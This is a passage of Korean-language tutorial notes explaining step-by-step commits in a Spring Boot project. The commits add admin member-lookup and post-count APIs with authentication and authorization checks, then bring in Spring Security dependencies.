- 로그인하지 않았거나 인증정보가 틀리면 `rq.getActor()`가 예외를 던지고, 그 응답은 예전처럼 `GlobalExceptionHandler`가 `RsData` 양식(`401-1` 등)으로 만듭니다. 성공 응답만 간소화된 것입니다.
- `MemberDto` import는 회원가입·로그인 응답에서 계속 쓰므로 남아 있습니다.

| 경우 | 요청 | 응답 |
|---|---|---|
| 로그인 함 | `GET /api/v1/members/me`, `Authorization: Bearer <user1의 apiKey>` | 200, `{"id":3,"createDate":"...","modifyDate":"...","username":"user1","name":"유저1"}` |
| 로그인 안 함 | `GET /api/v1/members/me`, 헤더·쿠키 없음 | 401, `{"resultCode":"401-1","msg":"로그인 후 이용해주세요."}` |

**테스트 결과**: `./gradlew test` 전체 통과 (33개)

## 92강: 관리자용 회원 단건조회 API

90강의 다건조회에 이어, 회원 한 명을 `id`로 조회하는 `GET /api/v1/adm/members/{id}`를 만듭니다. 응답은 91강의 내 정보와 같은 `MemberWithUsernameDto` 하나입니다. 차이는 내 정보가 "로그인한 나"를 조회하는 데 비해, 이 API는 관리자가 **아무 회원이나** 주소의 `id`로 골라 조회한다는 점입니다.

이번에는 다시 테스트를 먼저 쓰고(087) 구현합니다(088). 아직 관리자 체크는 없습니다(93강).

### 커밋 087: 관리자용 회원 단건조회 테스트 추가 (92강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/test/java/com/back/domain/member/member/controller/ApiV1AdmMemberControllerTest.java` | 단건조회 테스트 `t2` 추가 |

**이 커밋의 `t2`는 실패하는 것이 정상입니다.** `ApiV1AdmMemberController`에 `GET /api/v1/adm/members/{id}`를 처리하는 `getItem` 메서드가 아직 없기 때문입니다. 테스트는 메서드 이름을 문자열(`"getItem"`)로만 확인하므로 컴파일은 됩니다. 다음 커밋(088)에서 구현합니다.

#### 코드 상세 설명

> 줄 번호는 087 커밋(원본 태그 092) 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `ApiV1AdmMemberControllerTest.java`**

```java
60      @Test
61      @DisplayName("단건조회")
62      void t2() throws Exception {
63          int id = 1;
64
65          ResultActions resultActions = mvc
66                  .perform(
67                          get("/api/v1/adm/members/" + id)
68                  )
69                  .andDo(print());
70
71          Member member = memberService.findById(id).get();
72
73          resultActions
74                  .andExpect(handler().handlerType(ApiV1AdmMemberController.class))
75                  .andExpect(handler().methodName("getItem"))
76                  .andExpect(status().isOk())
77                  .andExpect(jsonPath("$.id").value(member.getId()))
78                  .andExpect(jsonPath("$.createDate").value(Matchers.startsWith(member.getCreateDate().toString().substring(0, 20))))
79                  .andExpect(jsonPath("$.modifyDate").value(Matchers.startsWith(member.getModifyDate().toString().substring(0, 20))))
80                  .andExpect(jsonPath("$.username").value(member.getUsername()))
81                  .andExpect(jsonPath("$.name").value(member.getName()));
82      }
```

- **[63]** 1번 회원을 조회합니다. `BaseInitData`가 가장 먼저 만드는 `system` 회원입니다.
- **[67]** 주소 끝에 `id`를 붙여 `GET /api/v1/adm/members/1`을 보냅니다. 다건조회와 마찬가지로 아직 인증정보는 보내지 않습니다.
- **[71]** 기대값으로 쓸 회원을 테스트에서 직접 조회합니다. 75강에서 추가한 `MemberService.findById`입니다.
- **[75]** 처리할 메서드 이름은 `getItem`입니다. 글 컨트롤러에서 다건조회 `getItems`, 단건조회 `getItem`으로 지은 것과 같은 규칙입니다.
- **[77~81]** 응답은 배열이 아니라 객체 하나이므로 `$.id`처럼 최상위에서 바로 찾습니다. 항목은 `MemberWithUsernameDto`의 다섯 개입니다.

**테스트 결과**: `./gradlew test` 34개 중 1개 실패

- 실패: `ApiV1AdmMemberControllerTest > 단건조회`

### 커밋 088: 관리자용 회원 단건조회 `GET /api/v1/adm/members/{id}` 구현 (92강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/domain/member/member/controller/ApiV1AdmMemberController.java` | 단건조회 메서드 `getItem` 추가, `PathVariable` import |

087에서 추가한 단건조회 테스트를 통과시키는 구현입니다.

#### 코드 상세 설명

> 줄 번호는 088 커밋(원본 태그 092-2) 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `ApiV1AdmMemberController.java`**

```java
12  import org.springframework.web.bind.annotation.PathVariable;
...
36      @GetMapping("/{id}")
37      @Transactional(readOnly = true)
38      public MemberWithUsernameDto getItem(
39              @PathVariable int id
40      ) {
41          Member member = memberService.findById(id).get();
42
43          return new MemberWithUsernameDto(member);
44      }
```

- **[36]** 클래스 주소와 합쳐 `GET /api/v1/adm/members/{id}`입니다. `{id}`는 주소의 그 자리에 오는 값을 받는 자리표시자입니다.
- **[39]** `@PathVariable`이 주소의 `{id}` 부분을 꺼내 `int`로 바꿔 넣어 줍니다. 매개변수 이름이 `id`라서 `{id}`와 짝지어집니다.
- **[41]** `findById`는 `Optional<Member>`를 돌려주고, `.get()`으로 회원을 꺼냅니다. 없는 `id`를 요청하면 `.get()`이 `NoSuchElementException`을 던집니다. 이 커밋에서는 없는 회원에 대한 별도 처리를 하지 않습니다(강의 원본 그대로).
- **[43]** 91강의 내 정보처럼 `MemberWithUsernameDto`를 그대로 돌려주므로, 응답 본문은 회원 정보 객체 하나이고 상태 코드는 200입니다.

| 경우 | 요청 | 응답 |
|---|---|---|
| 있는 회원 | `GET /api/v1/adm/members/1` | 200, `{"id":1,"createDate":"...","modifyDate":"...","username":"system","name":"시스템"}` |

**테스트 결과**: `./gradlew test` 전체 통과 (34개)

## 93강: 관리자용 API는 관리자만 쓸 수 있게

90·92강에서 만든 관리자용 회원 조회 API는 지금 누구나 호출할 수 있습니다. 이번 강에서 **관리자 역할을 가진 사용자만** 쓸 수 있도록 막습니다. 90강 노트에서 미리 본 모양 그대로, 각 엔드포인트 맨 앞에서 `rq.getActor()`로 인증하고 `actor.isAdmin()`이 아니면 `403-1 권한이 없습니다.`를 던집니다.

"관리자"를 판단하는 기준은 아직 별도의 역할(role) 정보 없이 `Member.isAdmin()`이 username으로 정합니다. `BaseInitData`가 만드는 샘플 회원 중 `system`과 `admin`이 관리자이고, `user1`~`user3`은 일반 회원입니다.

| 경우 | 결과 |
|---|---|
| 인증정보 없음·틀림 | `rq.getActor()`에서 `401-1`·`401-2`·`401-3` (인증 실패) |
| 일반 회원(`user1` 등) | `403-1 권한이 없습니다.` (인가 실패) |
| 관리자(`system`, `admin`) | 200, 조회 결과 |

이 체크 코드가 `getItems`와 `getItem`에 똑같이 들어갑니다. 90강에서 말한 "엔드포인트마다 인증·인가 코드를 반복해야 한다"는 문제가 실제 코드로 드러나는 지점입니다. 테스트를 먼저 바꾸고(089), 구현합니다(090).

### 커밋 089: 관리자 회원 조회 테스트에 관리자 인증과 권한 없음 케이스 추가 (93강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/test/java/com/back/domain/member/member/controller/ApiV1AdmMemberControllerTest.java` | 다건조회 `t1`·단건조회 `t2`에 `admin`의 apiKey 헤더 추가, 일반 회원(`user1`)으로 요청하면 403인지 보는 `t3`(다건)·`t4`(단건) 추가 |

**이 커밋에서 `t3`, `t4`는 실패하는 것이 정상입니다.** 컨트롤러에 아직 관리자 체크가 없어서 `user1`이 요청해도 200이 나오기 때문입니다. `t1`, `t2`는 지금도 통과합니다(헤더를 보내도 아직 읽지 않을 뿐입니다). 다음 커밋(090)에서 관리자 체크를 넣습니다.

#### 코드 상세 설명

> 줄 번호는 089 커밋(원본 태그 093) 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `ApiV1AdmMemberControllerTest.java`**

```java
32      @Test
33      @DisplayName("다건조회")
34      void t1() throws Exception {
35          Member actor = memberService.findByUsername("admin").get();
36          String actorApiKey = actor.getApiKey();
37
38          ResultActions resultActions = mvc
39                  .perform(
40                          get("/api/v1/adm/members")
41                                  .header("Authorization", "Bearer " + actorApiKey)
42                  )
43                  .andDo(print());
...
64      @Test
65      @DisplayName("다건조회, without permission")
66      void t3() throws Exception {
67          Member actor = memberService.findByUsername("user1").get();
68          String actorApiKey = actor.getApiKey();
69
70          ResultActions resultActions = mvc
71                  .perform(
72                          get("/api/v1/adm/members")
73                                  .header("Authorization", "Bearer " + actorApiKey)
74                  )
75                  .andDo(print());
76
77          resultActions
78                  .andExpect(handler().handlerType(ApiV1AdmMemberController.class))
79                  .andExpect(handler().methodName("getItems"))
80                  .andExpect(status().isForbidden())
81                  .andExpect(jsonPath("$.resultCode").value("403-1"))
82                  .andExpect(jsonPath("$.msg").value("권한이 없습니다."));
83      }
...
86      @Test
87      @DisplayName("단건조회")
88      void t2() throws Exception {
89          Member actor = memberService.findByUsername("admin").get();
90          String actorApiKey = actor.getApiKey();
91
92          int id = 1;
93
94          ResultActions resultActions = mvc
95                  .perform(
96                          get("/api/v1/adm/members/" + id)
97                                  .header("Authorization", "Bearer " + actorApiKey)
98                  )
99                  .andDo(print());
...
114     @Test
115     @DisplayName("단건조회, without permission")
116     void t4() throws Exception {
117         Member actor = memberService.findByUsername("user1").get();
118         String actorApiKey = actor.getApiKey();
...
122         ResultActions resultActions = mvc
123                 .perform(
124                         get("/api/v1/adm/members/" + id)
125                                 .header("Authorization", "Bearer " + actorApiKey)
126                 )
127                 .andDo(print());
128
129         resultActions
130                 .andExpect(handler().handlerType(ApiV1AdmMemberController.class))
131                 .andExpect(handler().methodName("getItem"))
132                 .andExpect(status().isForbidden())
133                 .andExpect(jsonPath("$.resultCode").value("403-1"))
134                 .andExpect(jsonPath("$.msg").value("권한이 없습니다."));
135     }
```

- **[35~36]**, **[89~90]** 관리자 계정 `admin`을 찾아 그 apiKey를 꺼냅니다. 내 정보 테스트에서 `user1`의 apiKey를 쓰던 것과 같은 방식입니다.
- **[41]**, **[97]** `Authorization: Bearer {apiKey}` 헤더를 붙입니다. 엑세스 토큰 없이 apiKey만 보내도 75강의 `getActor`는 apiKey로 회원을 찾습니다. 나머지 검사(응답 내용)는 바뀌지 않았습니다.
- **[64~83]** **권한 없음 케이스(다건).** 일반 회원 `user1`의 apiKey로 같은 주소를 요청합니다.
  - **[78~79]** 요청은 `getItems`까지 도착해야 합니다. 거절은 컨트롤러 메서드 안에서 일어나기 때문입니다.
  - **[80]** `isForbidden()`은 HTTP **403 Forbidden**을 기대합니다. 누구인지는 알지만(인증 성공) 권한이 없을 때 쓰는 상태 코드입니다. 인증 자체가 안 됐을 때의 401과 구분됩니다(27강).
  - **[81~82]** 응답 본문은 `RsData` 양식의 `403-1`, `권한이 없습니다.`입니다. 성공 응답은 DTO만 돌려주지만, 예외 응답은 `GlobalExceptionHandler`가 `RsData`로 만들기 때문에 `$.resultCode`로 검사할 수 있습니다.
- **[114~135]** **권한 없음 케이스(단건).** `t3`와 같은 내용을 단건조회(`getItem`)에 대해 확인합니다.
- 메서드 이름 `t3`이 `t2`보다 위에 있는 것은 강의 원본 그대로입니다. JUnit은 메서드 이름 순서와 상관없이 각 테스트를 독립적으로 실행합니다.

**테스트 결과**: `./gradlew test` 36개 중 2개 실패

- 실패: `ApiV1AdmMemberControllerTest > 다건조회, without permission`
- 실패: `ApiV1AdmMemberControllerTest > 단건조회, without permission`

### 커밋 090: `Member.isAdmin` 추가, 관리자용 회원 조회에 인증·인가 체크 (93강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/domain/member/member/entity/Member.java` | username이 `system`이나 `admin`이면 `true`를 돌려주는 `isAdmin` 추가 |
| `src/main/java/com/back/domain/member/member/controller/ApiV1AdmMemberController.java` | `Rq` 주입. `getItems`·`getItem` 맨 앞에서 `rq.getActor()`로 인증하고, 관리자가 아니면 `403-1` |

089에서 추가한 권한 없음 테스트(`t3`, `t4`)를 통과시키는 구현입니다. 이제 관리자용 회원 조회 API는 `system`, `admin`만 쓸 수 있습니다.

#### 코드 상세 설명

> 줄 번호는 090 커밋(원본 태그 093-2) 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `Member.java`**

```java
22      public Member(int id, String username, String name) {
23          setId(id);
24          this.username = username;
25          setName(name);
26      }
...
47      public boolean isAdmin() {
48          if ("system".equals(username)) return true;
49          if ("admin".equals(username)) return true;
50
51          return false;
52      }
```

- **[47~52]** 이 회원이 관리자인지 알려 주는 메서드입니다. 아직 회원에 역할(role)을 저장하는 필드가 없으므로, **username이 `system` 또는 `admin`이면 관리자**로 정합니다. 둘 다 `BaseInitData`가 만드는 샘플 회원입니다.
- **[48~49]** `"system".equals(username)`처럼 문자열 상수 쪽에서 `equals`를 부르면, `username`이 `null`이어도 `NullPointerException` 없이 `false`가 됩니다.
- **[22~26]** 기존 코드입니다. 엑세스 토큰이 유효하면 `getActor`는 DB 조회 없이 이 생성자로 회원 객체를 만듭니다(84강, `name`은 86강에서 추가). 이 객체에도 `username`은 들어 있으므로, `isAdmin`은 apiKey로 인증하든 엑세스 토큰으로 인증하든 똑같이 동작합니다.

**② `ApiV1AdmMemberController.java`**

```java
 7  import com.back.global.exception.ServiceException;
 8  import com.back.global.rq.Rq;
...
26      private final MemberService memberService;
27      private final Rq rq;
28
29      @GetMapping
30      @Transactional(readOnly = true)
31      public List<MemberWithUsernameDto> getItems() {
32          Member actor = rq.getActor();
33
34          if (!actor.isAdmin())
35              throw new ServiceException("403-1", "권한이 없습니다.");
36
37          List<Member> members = memberService.findAll();
...
44      @GetMapping("/{id}")
45      @Transactional(readOnly = true)
46      public MemberWithUsernameDto getItem(
47              @PathVariable int id
48      ) {
49          Member actor = rq.getActor();
50
51          if (!actor.isAdmin())
52              throw new ServiceException("403-1", "권한이 없습니다.");
53
54          Member member = memberService.findById(id).get();
```

- **[27]** 글·회원 컨트롤러처럼 `Rq`를 주입받습니다. `final` 필드라 `@RequiredArgsConstructor`가 만든 생성자로 들어옵니다.
- **[32]**, **[49]** **인증.** 요청을 보낸 회원을 알아냅니다. 인증정보가 없거나 틀리면 여기서 `401-1`·`401-2`·`401-3` 예외가 나고 아래로 내려가지 않습니다.
- **[34~35]**, **[51~52]** **인가.** 인증된 회원이 관리자가 아니면 `ServiceException("403-1", "권한이 없습니다.")`을 던집니다. `GlobalExceptionHandler`가 결과 코드 앞자리(`403`)를 HTTP 상태로 써서 응답합니다.
- 체크를 통과한 뒤의 조회 코드는 그대로입니다. 인증 1줄과 인가 2줄이 두 메서드에 똑같이 반복되고, 관리자용 엔드포인트가 늘어날 때마다 이 코드도 함께 늘어납니다.

| 경우 | 요청 | 응답 |
|---|---|---|
| 관리자 | `GET /api/v1/adm/members`, `Authorization: Bearer <admin의 apiKey>` | 200, 회원 목록 배열 |
| 일반 회원 | `GET /api/v1/adm/members`, `Authorization: Bearer <user1의 apiKey>` | 403, `{"resultCode":"403-1","msg":"권한이 없습니다."}` |
| 로그인 안 함 | `GET /api/v1/adm/members`, 헤더·쿠키 없음 | 401, `{"resultCode":"401-1","msg":"로그인 후 이용해주세요."}` |
| 관리자 (단건) | `GET /api/v1/adm/members/1`, `Authorization: Bearer <admin의 apiKey>` | 200, 1번 회원 정보 |
| 일반 회원 (단건) | `GET /api/v1/adm/members/1`, `Authorization: Bearer <user1의 apiKey>` | 403, `403-1` |

**테스트 결과**: `./gradlew test` 전체 통과 (36개)

## 94강: 관리자용 게시물 통계 API

관리자용 API를 글 쪽에도 하나 만듭니다. 전체 글 수를 알려 주는 `GET /api/v1/adm/posts/count`입니다. 회원과 마찬가지로 관리자용 글 API는 `ApiV1AdmPostController`로 따로 두고, 주소에 `adm`을 넣습니다. 응답은 `{"all": 글 수}` 모양의 객체입니다.

그리고 93강과 똑같이 맨 앞에 인증·인가 체크를 넣습니다. 새 관리자용 엔드포인트를 하나 만들 때마다 같은 체크를 또 복사해 넣어야 한다는 점을 다시 확인하는 강입니다.

커밋은 세 개입니다. 빈 컨트롤러와 테스트를 먼저 만들고(091), 구현한 뒤(092), 관리자 권한 체크를 추가합니다(093).

### 커밋 091: 관리자용 글 컨트롤러 뼈대와 글 수 조회 테스트 추가 (94강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/domain/post/post/controller/ApiV1AdmPostController.java` | 새 파일. 주소(`/api/v1/adm/posts`)와 문서용 어노테이션만 있는 빈 컨트롤러 |
| `src/test/java/com/back/domain/post/post/controller/ApiV1AdmPostControllerTest.java` | 새 파일. 글 수 조회 테스트 `t1` |

**이 커밋의 `t1`은 실패하는 것이 정상입니다.** 컨트롤러에 `/count`를 처리하는 `count` 메서드가 아직 없기 때문입니다. 테스트가 `ApiV1AdmPostController.class`를 직접 참조하므로, 컴파일이 되도록 빈 컨트롤러 클래스를 함께 만들어 둡니다. 다음 커밋(092)에서 구현합니다.

#### 코드 상세 설명

> 줄 번호는 091 커밋(원본 태그 094) 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `ApiV1AdmPostController.java`**

```java
 9  @RestController
10  @RequestMapping("/api/v1/adm/posts")
11  @RequiredArgsConstructor
12  @Tag(name = "ApiV1AdmPostController", description = "관리자용 API 글 컨트롤러")
13  @SecurityRequirement(name = "bearerAuth")
14  public class ApiV1AdmPostController {
15
16  }
```

- **[10]** 글 API(`/api/v1/posts`)에 `adm`을 넣은 관리자용 주소입니다. 90강의 `ApiV1AdmMemberController`와 같은 규칙입니다.
- **[11~13]** 클래스 어노테이션도 `ApiV1AdmMemberController`와 같은 구성입니다. 아직 필드가 없어 `@RequiredArgsConstructor`가 만드는 생성자에는 매개변수가 없습니다.

**② `ApiV1AdmPostControllerTest.java`**

```java
18  @ActiveProfiles("test")
19  @SpringBootTest
20  @AutoConfigureMockMvc
21  @Transactional
22  public class ApiV1AdmPostControllerTest {
23      @Autowired
24      private MockMvc mvc;
25
26      @Autowired
27      private PostService postService;
28
29      @Test
30      @DisplayName("count")
31      void t1() throws Exception {
32          ResultActions resultActions = mvc
33                  .perform(
34                          get("/api/v1/adm/posts/count")
35                  )
36                  .andDo(print());
37
38          resultActions
39                  .andExpect(handler().handlerType(ApiV1AdmPostController.class))
40                  .andExpect(handler().methodName("count"))
41                  .andExpect(status().isOk())
42                  .andExpect(jsonPath("$.all").value(postService.count()));
43      }
44  }
```

- **[18~21]** 다른 컨트롤러 테스트와 같은 설정입니다.
- **[34]** `GET /api/v1/adm/posts/count`로 요청합니다. 아직 인증정보는 보내지 않습니다(093에서 추가).
- **[40]** 처리할 메서드 이름은 `count`입니다.
- **[42]** 응답 본문의 `all` 값이 전체 글 수와 같은지 봅니다. 기대값은 `PostService.count()`로 테스트 안에서 직접 구합니다. `BaseInitData`가 글이 이미 있는지 확인할 때 쓰던 메서드입니다.

**테스트 결과**: `./gradlew test` 37개 중 1개 실패

- 실패: `ApiV1AdmPostControllerTest > count`

### 커밋 092: 관리자용 글 수 조회 `GET /api/v1/adm/posts/count` 구현 (94강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/domain/post/post/controller/ApiV1AdmPostController.java` | `PostService` 주입, 응답 본문 `AdmPostCountResBody`와 `count` 메서드 추가 |

091에서 추가한 글 수 조회 테스트를 통과시키는 구현입니다. 아직 관리자 체크는 없어서 누구나 호출할 수 있습니다.

#### 코드 상세 설명

> 줄 번호는 092 커밋(원본 태그 094-2) 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `ApiV1AdmPostController.java`**

```java
17  public class ApiV1AdmPostController {
18      private final PostService postService;
19
20
21      public record AdmPostCountResBody(
22              long all
23      ) {
24      }
25
26      @GetMapping("/count")
27      @Transactional(readOnly = true)
28      public AdmPostCountResBody count() {
29          return new AdmPostCountResBody(
30                  postService.count()
31          );
32      }
33  }
```

- **[18]** `PostService`를 주입받습니다. `final` 필드가 생겨서 `@RequiredArgsConstructor`가 이 필드를 받는 생성자를 만들어 줍니다.
- **[21~24]** 응답 본문용 `record`입니다. 로그인 응답의 `MemberLoginResBody`처럼 컨트롤러 안에 둡니다. 필드가 `all` 하나라서 JSON은 `{"all": 글 수}`가 됩니다. `PostService.count()`가 `long`을 돌려주므로 타입도 `long`입니다.- **[26]** 클래스 주소와 합쳐 `GET /api/v1/adm/posts/count`입니다.
- **[28~31]** 전체 글 수를 세어 `AdmPostCountResBody`에 담아 돌려줍니다. 90강 이후의 관리자용 API처럼 `RsData` 없이 응답 객체를 그대로 반환하므로 상태 코드는 200입니다.

| 경우 | 요청 | 응답 |
|---|---|---|
| 누구나 | `GET /api/v1/adm/posts/count` | 200, `{"all": <전체 글 수>}` |

**테스트 결과**: `./gradlew test` 전체 통과 (37개)

### 커밋 093: 관리자용 글 수 조회에 관리자 권한 체크 추가 (94강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/domain/post/post/controller/ApiV1AdmPostController.java` | `Rq` 주입. `count` 맨 앞에서 `rq.getActor()`로 인증하고, 관리자가 아니면 `403-1` |
| `src/test/java/com/back/domain/post/post/controller/ApiV1AdmPostControllerTest.java` | `MemberService` 주입, `t1`이 `admin`의 apiKey를 헤더로 보내도록 변경 |

93강의 관리자용 회원 조회와 똑같은 인증·인가 체크를 글 수 조회에도 넣습니다. 이번에는 구현과 테스트 수정을 한 커밋에 담았고, 관리자로 요청하는 성공 케이스만 고쳤습니다. 회원 쪽의 `t3`·`t4` 같은 권한 없음 테스트는 이 커밋에 없습니다(강의 원본 그대로).

#### 코드 상세 설명

> 줄 번호는 093 커밋(원본 태그 094-3) 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `ApiV1AdmPostController.java`**

```java
 3  import com.back.domain.member.member.entity.Member;
 4  import com.back.domain.post.post.service.PostService;
 5  import com.back.global.exception.ServiceException;
 6  import com.back.global.rq.Rq;
...
21      private final PostService postService;
22      private final Rq rq;
...
30      @GetMapping("/count")
31      @Transactional(readOnly = true)
32      public AdmPostCountResBody count() {
33          Member actor = rq.getActor();
34
35          if (!actor.isAdmin())
36              throw new ServiceException("403-1", "권한이 없습니다.");
37
38          return new AdmPostCountResBody(
39                  postService.count()
40          );
41      }
```

- **[22]** `Rq`를 주입받습니다.
- **[33]** **인증.** 인증정보가 없거나 틀리면 여기서 `401-*` 예외가 납니다.
- **[35~36]** **인가.** 93강에서 만든 `Member.isAdmin()`으로 관리자인지 보고, 아니면 `403-1 권한이 없습니다.`입니다. `ApiV1AdmMemberController`의 두 메서드와 글자 하나 다르지 않은 코드가 세 번째로 들어갔습니다.

**② `ApiV1AdmPostControllerTest.java`**

```java
31      @Autowired
32      private MemberService memberService;
33
34      @Test
35      @DisplayName("count")
36      void t1() throws Exception {
37          Member actor = memberService.findByUsername("admin").get();
38          String actorApiKey = actor.getApiKey();
39
40          ResultActions resultActions = mvc
41                  .perform(
42                          get("/api/v1/adm/posts/count")
43                                  .header("Authorization", "Bearer " + actorApiKey)
44                  )
45                  .andDo(print());
```

- **[31~32]** 관리자 회원을 찾으려고 `MemberService`를 주입받습니다.
- **[37~38]**, **[43]** 93강의 회원 테스트와 같은 방식으로 `admin`의 apiKey를 `Authorization: Bearer {apiKey}` 헤더에 넣습니다. 이 헤더가 없으면 이제 `401-1`이 나서 테스트가 실패합니다. 응답 검사(`$.all`)는 그대로입니다.

| 경우 | 요청 | 응답 |
|---|---|---|
| 관리자 | `GET /api/v1/adm/posts/count`, `Authorization: Bearer <admin의 apiKey>` | 200, `{"all": <전체 글 수>}` |
| 일반 회원 | `GET /api/v1/adm/posts/count`, `Authorization: Bearer <user1의 apiKey>` | 403, `{"resultCode":"403-1","msg":"권한이 없습니다."}` |
| 로그인 안 함 | `GET /api/v1/adm/posts/count`, 헤더·쿠키 없음 | 401, `{"resultCode":"401-1","msg":"로그인 후 이용해주세요."}` |

**테스트 결과**: `./gradlew test` 전체 통과 (37개)

## 95강: 입구컷은 초반에 할수록 이후 로직이 간결해진다 (커밋 없음)

코드는 바꾸지 않습니다. 강의 노트에는 제목만 있습니다. 제목이 말하는 "입구컷"은 요청을 처리할 자격이 없는 경우를 **로직의 맨 앞에서 걸러 내고 끝내는 것**입니다.

94강에서 만든 관리자용 글 통계 API(`ApiV1AdmPostController.count`)가 바로 이 모양입니다.

```java
33          Member actor = rq.getActor();
34
35          if (!actor.isAdmin())
36              throw new ServiceException("403-1", "권한이 없습니다.");
37
38          return new AdmPostCountResBody(
39                  postService.count()
40          );
```

(094-3 커밋 시점 `ApiV1AdmPostController.java`의 33~40줄)

- **[33]** 로그인하지 않았으면 `rq.getActor()` 안에서 이미 401 예외가 나서 여기서 멈춥니다.
- **[35~36]** 관리자가 아니면 403 예외로 멈춥니다.
- **[38~40]** 이 두 관문을 통과한 요청만 남으므로, 본래 하려던 일(글 개수 세기)은 "로그인했나?", "관리자인가?"를 다시 신경 쓰지 않고 한 줄로 끝납니다.

입구에서 걸러 낼수록 뒤쪽 코드는 "이미 자격이 확인된 요청"만 다루면 되므로 간결해집니다. 99~100강에서는 이 입구컷을 액션 메서드 안이 아니라 **액션 메서드가 실행되기도 전**, 즉 스프링 시큐리티로 옮기는 그림을 봅니다.

## 96강: 스프링 시큐리티 의존성 추가, 시큐리티는 우리 인증을 모르고 독단적으로 작동한다

지금까지 인증(누구인가)과 인가(무엇을 할 수 있는가)는 전부 우리가 직접 했습니다. `Rq.getActor()`로 요청한 회원을 찾고, 컨트롤러에서 `if`문으로 작성자인지·관리자인지 확인했습니다. 이번 강부터 **스프링 시큐리티**를 도입합니다.

**스프링 시큐리티란**

- 웹사이트에서 누가 로그인했는지 확인하고, 그 사람이 어떤 기능을 쓸 수 있는지 정해 주는 프레임워크입니다.
- 예를 들어 선생님만 볼 수 있는 페이지가 있다면, 학생이 들어오지 못하게 막아 줍니다.
- 인증·권한 체크를 직접 하지 않아도 시큐리티가 대신 해 주므로 개발이 쉬워집니다. 물론 인증을 시큐리티 방식이 아닌 **우리 방식으로 커스터마이즈**할 수도 있고, JWT를 쓰면 보통 그렇게 합니다. 이 강의도 그 길로 갑니다.

**직접 구현 vs 스프링 시큐리티**

| 구분 | 직접 인증/인가 구현 | 스프링 시큐리티 사용(선언적) |
|---|---|---|
| 인증/인가 방식 | 코드 안에서 직접 처리 | 어노테이션, 설정 파일 등으로 선언 |
| 인터셉터/필터 사용 | 사용하지 않음(컨트롤러에서 직접) | 필터/인터셉터 기반으로 동작 |
| 권한 체크 위치 | 각 API/컨트롤러에서 `if`문 등으로 | 어노테이션(`@PreAuthorize` 등) 혹은 설정 파일 |
| 유지보수/확장성 | 변경 시 여러 곳 수정 필요 | 설정/어노테이션만 변경하면 됨 |
| 표준화/일관성 | 개발자마다 다를 수 있음 | 프레임워크가 일관성 보장 |
| 학습 곡선 | 쉽고 직관적이나 복잡해질 수 있음 | 초반 진입장벽이 있으나 강력함 |

**아무 설정도 하지 않은 시큐리티의 기본 동작.** 의존성만 추가하고 설정을 하나도 하지 않으면 시큐리티는 디폴트 세팅으로 작동합니다.

- 시큐리티는 자체적인 사용자(강의 표현으로 "user 테이블")를 가지고 있습니다. 나중에 설정을 통해 이것은 쓰지 않게 해야 합니다.
- **로그인한 사용자만** 사이트의 모든 기능을 쓸 수 있습니다. 로그인하지 않은 사람이 어떤 요청을 하든 "먼저 로그인부터 해!"라고 막습니다.
- 쉽게 말해 "로그인 안 한 사람은 아무것도 못 하게 문을 잠가 주는 경비원"입니다.

문제는 이 경비원이 **우리의 인증 방식(apiKey, 엑세스 토큰)을 전혀 모른다**는 점입니다. 우리 API는 `Authorization` 헤더나 쿠키로 로그인 상태를 알리지만, 시큐리티는 그것을 로그인으로 인정하지 않습니다. 그래서 의존성을 넣는 순간 시큐리티가 **독단적으로** 요청을 막습니다. 97강에서 설정을 추가해 일단 모든 요청을 허용하고, 99강부터 시큐리티가 우리 인증을 이해하게 만드는 작업을 시작합니다.

### 커밋 094: `spring-boot-starter-security` 의존성 추가 (96강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `build.gradle.kts` | `spring-boot-starter-security`(구현용)와 `spring-boot-starter-security-test`(테스트용) 의존성 추가 |

의존성 두 줄만 추가하고 설정 코드는 하나도 없습니다. 그래서 96강에서 본 대로 시큐리티가 **디폴트 세팅**으로 작동합니다. 시큐리티는 우리 apiKey·엑세스 토큰을 로그인으로 인정하지 않으므로, 이 커밋 시점에는 시큐리티가 우리 API 요청을 막습니다. 이 상태를 97강의 `SecurityConfig`로 풉니다.

#### 코드 상세 설명

> 줄 번호는 094 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `build.gradle.kts`**

```kotlin
21  dependencies {
22  	implementation("org.springframework.boot:spring-boot-h2console")
23  	implementation("org.springframework.boot:spring-boot-starter-data-jpa")
24  	implementation("org.springframework.boot:spring-boot-starter-validation")
25  	implementation("org.springframework.boot:spring-boot-starter-webmvc")
26  	implementation("org.springframework.boot:spring-boot-starter-security")
27  	implementation("org.springdoc:springdoc-openapi-starter-webmvc-ui:3.2.1")
...
35  	testImplementation("org.springframework.boot:spring-boot-starter-data-jpa-test")
36  	testImplementation("org.springframework.boot:spring-boot-starter-validation-test")
37  	testImplementation("org.springframework.boot:spring-boot-starter-webmvc-test")
38  	testImplementation("org.springframework.boot:spring-boot-starter-security-test")
```

